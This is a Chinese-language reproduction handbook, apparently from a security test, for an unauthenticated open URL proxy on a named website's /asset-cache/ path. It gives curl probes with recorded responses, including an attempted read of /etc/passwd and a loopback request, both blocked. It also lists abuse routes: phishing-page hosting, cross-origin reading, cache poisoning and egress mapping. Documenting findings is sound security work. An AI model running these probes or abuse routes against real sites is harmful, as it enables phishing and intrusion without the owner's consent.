# tactics-strategy.com /asset-cache/ 开放 URL 代理 —— 复现手册

## 0. 要素
- 入口：`https://<target>/asset-cache/<URL-encoded 远程 URL>`
- 认证：无（无需 Cookie / Token）
- 依赖：仅需站点可达，出网正常
- 归类：server-side request validation（ssrf 家族中的「开放 URL 代理」子类）

## 1. 基线探活（任意外链）
```bash
curl -sS -D - 'https://<target>/asset-cache/https%3A%2F%2Fexample.com%2F' | head -40
```
实测回显（2026-11-10）：
```
HTTP/2 200
content-type: text/html; charset=utf-8
access-control-allow-origin: *
cache-control: public, s-maxage=31536000, max-age=604800, immutable

<!doctype html><html lang=en>...<title>Example Domain</title>...
```
判据（三者同时成立才叫「开放 URL 代理」）：
1. 状态 200 且正文是远端页面的真实内容；
2. content-type 跟随远端（这里是 text/html，取图片时应为 image/*）；
3. 响应头带 `access-control-allow-origin: *`（任意站点可跨域读取）。

## 2. 同源内容代理（确认不是只白名单了 example.com）
```bash
curl -sS -D - 'https://<target>/asset-cache/https%3A%2F%2F<target>%2Frobots.txt'
# HTTP/2 200, content-type: text/plain; charset=utf-8, 601B，正文=站点 robots.txt 原文
```
要点：代理会忠实回传远端的 状态码 / 正文 / Content-Type，可作为「读任意 URL 内容」的原语。

## 3. 负面判据（不要当成 SSRF 成功）
```bash
curl -sS -D - 'https://<target>/asset-cache/'                                # 400 Missing URL parameter
curl -sS -D - 'https://<target>/asset-cache/file%3A%2F%2F%2Fetc%2Fpasswd'    # 400 Invalid URL scheme
curl -sS -D - 'https://<target>/asset-cache/http%3A%2F%2F127.0.0.1%2F'       # 403 Origin returned error: 403
```
结论：
- 仅允许 http / https 两种 scheme，file/gopher/dict 一律 400；
- 回环地址在代理侧（或源站）被 403 拦住 ⇒ 内网 SSRF 未坐实；
- 因此本条定位为「未授权开放外链代理 + 通配 CORS + 长不可变缓存」，而非内网穿透。

## 4. 编码注意
- 远程 URL 必须整体 URL-encode，冒号斜杠都要编码：`https://x/y` → `https%3A%2F%2Fx%2Fy`。
- 不编码时路径里的 `//`、`?` 会被路由/查询串吞掉，表现为 400 Missing URL parameter 或截断取到错误地址。
- 二次编码（`%253A`）通常会让代理把 `%3A` 当字面量，解析失败。

## 5. 影响与利用面
1. **内容托管洗白**：任意外部 HTML/JS 通过受信主域回显，攻击者可把钓鱼页/伪造公告挂在 `www.<target>/asset-cache/...` 链接下分发。
2. **跨域可读**：`ACAO: *` 使得任意站点 JS 可 fetch 该代理路径并读取正文（含远端返回的敏感页面）。
3. **长缓存投毒/内容伪装**：`s-maxage=31536000, immutable` 意味着按 URL 缓存一年，源站内容变更后边缘仍返回旧内容；同一 URL 可被用来长期固定一份伪装内容。
4. **探测外发能力**：改变外链目标即可判断服务端出网策略（哪些域/端口可达），为后续 SSRF 面测绘打底（注意回环与内网已被拦）。

## 6. 失败排查表
| 现象 | 原因 | 处理 |
|---|---|---|
| 400 Missing URL parameter | URL 未编码 / 被 `?` 截断 | 整体 urlencode，或把 query 一并编码 |
| 400 Invalid URL scheme | 用了 file/gopher/ftp | 只能 http/https |
| 403 Origin returned error: 403 | 回环/内网被代理侧拦；或远端自身 403 | 换成已知 200 的外链对照再判定 |
| 200 但正文是错误页 | 远端反爬 / 需要 UA | 换可控目标（example.com / 自建页面）对照 |
| 响应头无 ACAO | 走的是别的路由或缓存层 | 直接命中 /asset-cache/ 原始路径，别带额外前缀 |

## 7. 取证留档
原始请求/响应头与正文已按时间戳落盘于任务产物目录 `probes/`（`20261110-060918_assetcache_example.{hdr,body}` 等），复测时建议同样保留 hdr+body 以便比对缓存头。